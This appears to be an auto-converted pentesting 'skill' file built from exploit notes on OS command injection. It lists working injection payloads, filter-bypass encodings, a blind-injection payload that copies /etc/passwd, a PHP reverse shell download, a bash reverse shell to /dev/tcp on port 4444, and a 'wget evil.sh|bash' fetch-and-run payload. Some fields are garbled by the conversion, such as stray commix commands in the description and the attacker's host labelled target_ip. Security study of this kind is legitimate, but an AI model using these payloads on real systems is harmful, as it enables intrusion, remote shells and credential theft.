---
id: challenge-os-command-injection-bd090c
name: os command injection
description: commix commix.py -u https://example.com/?name=test commix.py -u https://example.com/ --method=POST -d "name=test" Use --batch option for default behavior without user input.
category: pwn
triggers: [os command injection, general, unknown, command, injection]
tools: [wget, netcat, python, file, tcpdump]
artifacts: [.txt, .jpg]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-6db3c0439a79
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# os command injection

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-6db3c0439a79.json` (`TECH-1E982D94372EB14C`)
**Source validation:** `imported`

## When to use

- os command injection
- general
- Unknown

## Steps

### 1. Basic Payloads

If the payload includes whitespaces (' '), we need to change it to '+' or URL encoding ('%20'). Documented artifact: /api/cmd/whoami /command/whoami /?cmd=whoami /?cmd=;id /?cmd=ls /?cmd=ls .. /?cmd=ls ../ /?cmd=ls /home ?cmd=ls /home # /?cmd=`ping -c 1 {target_ip}` /?file=example.txt; echo $(ls -al /) /?file=example.txt; echo $(ls -al /) | /?q=;system($_GET[cmd])&cmd=whoami /?q=${system($_GET[cmd])}&cmd=whoami /?productId=1&stockId=1|whoami /?productId=1&stockId=1|id /?file=example.txt | systeminfo # /?file=example.txt ; systeminfo # /?file=example.txt') ; systeminfo #

### 2. URL Encoding

We may be able to bypass specific character filter by encoding them.

```bash
# %0A: newline
/?cmd=ls%0Aid
# %250A: newline (double encoding)
/?cmd=ls%250Aid
# Adding at the end.
/?cmd=ls%0Aid%0A

# %26: &
/?cmd=ls%26id
# %2526: & (double encoding)
/?cmd=ls%2526id
# &&
/?cmd=ls%26%26id
/?cmd=ls%2526%2526id

# %3B: ;
/?cmd=ls%3Bid
# %253B: ; (double encoding)
/?cmd=ls%253Bid
```

### 3. Null-terminator

Sometimes, we need to put a null-terminator to ignore subsequent code given by the target application.

```bash
# URL encoding (%00)
?cmd=ls /home%00
# Escape sequence (\0, \00)
?cmd=ls /home\0
?cmd=ls /home\00
```

### 4. Bypass Whitespace Filter

Reference: https://www.ctfnote.com/web/os-command-injection/whitespace-bypass If the website filters whitespaces and we cannot inject OS command including spaces e.g. 'sleep 5', we can insert Internal Field Separator (IFS) as whitespace:

```bash
$IFS$9
# or
${IFS}
```

### 5. Payload Examples:

Below is the ping -c 1 {target_ip} command: Documented artifact: /?cmd=ping$IFS$9-c$IFS$91$IFS${target_ip} /?cmd=ping${IFS}-c${IFS}1${IFS}{target_ip}

### 6. Ping

Try pinging to our local machine for checking if our command injection achieves. To confirm the result, start tcpdump in our local machine. Then execute ping command in POST request. Below are examples for POST data.

```bash
# -i: Interface e.g. eth0, tun0
sudo tcpdump -i eth0 icmp
```

### 7. Ping (command 2)

Try pinging to our local machine for checking if our command injection achieves. To confirm the result, start tcpdump in our local machine. Then execute ping command in POST request. Below are examples for POST data.

```bash
file=example.jpg&filetype=png;ping+-c+1+{target_ip}
```

### 8. PHP Reverse Shell

Reference: https://book.hacktricks.xyz/pentesting-web/command-injection#examples

```bash
# 1. Download PHP payload
wget https://github.com/pentestmonkey/php-reverse-shell/blob/master/php-reverse-shell.php -O shell.php

# 2. Edit `ip` and `port` values.
vim shell.php

# 3. Send payload & get shell (run `nc -lvnp ` in another terminal before doing this)
/?cmd=ls%0Awget+http://{target_ip}/shell.php+-O+/tmp/shell.php%0Aphp+/tmp/shell.php
```

### 9. Blind Command Injection (Time Delay)

Use ping command to check if the website will be loaded with time delay. If we find the command can be executed, we can execute the other commands as below.

**Expected:** name=michael&email=michael@example.com||ping+-c+10+127.0.0.1||&message=hello email=test@test.com;ping+-c+15+127.0.0.1+#&message=hello ... email=test@test.com;cp+/etc/passwd+./+#&message=hello

### 10. Indirect Payloads with Shell Script

If we cannot inject command directly as above, try injecting from files. Create a shell script. The filename here is evil.sh. Host this file by starting web server in the directory where the evil.sh exists. In target website, inject command to let target server download the shell script and execute it. Before that, we need to start listerner by nc -lvnp 4444 in another terminal in local machine. Here is the example. We might get a shell.

```bash
#!/bin/bash
bash -c 'bash -i >& /dev/tcp/{target_ip}/4444 0>&1'
```

### 11. Indirect Payloads with Shell Script (command 2)

If we cannot inject command directly as above, try injecting from files. Create a shell script. The filename here is evil.sh. Host this file by starting web server in the directory where the evil.sh exists. In target website, inject command to let target server download the shell script and execute it. Before that, we need to start listerner by nc -lvnp 4444 in another terminal in local machine. Here is the example. We might get a shell.

```bash
sudo python3 -m http.server 80
```

### 12. Indirect Payloads with Shell Script (command 3)

If we cannot inject command directly as above, try injecting from files. Create a shell script. The filename here is evil.sh. Host this file by starting web server in the directory where the evil.sh exists. In target website, inject command to let target server download the shell script and execute it. Before that, we need to start listerner by nc -lvnp 4444 in another terminal in local machine. Here is the example. We might get a shell.

```bash
/?cmd=ls;wget+http://{target_ip}/evil.sh|bash
```

## Placeholders to review

`IFS`, `PHP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
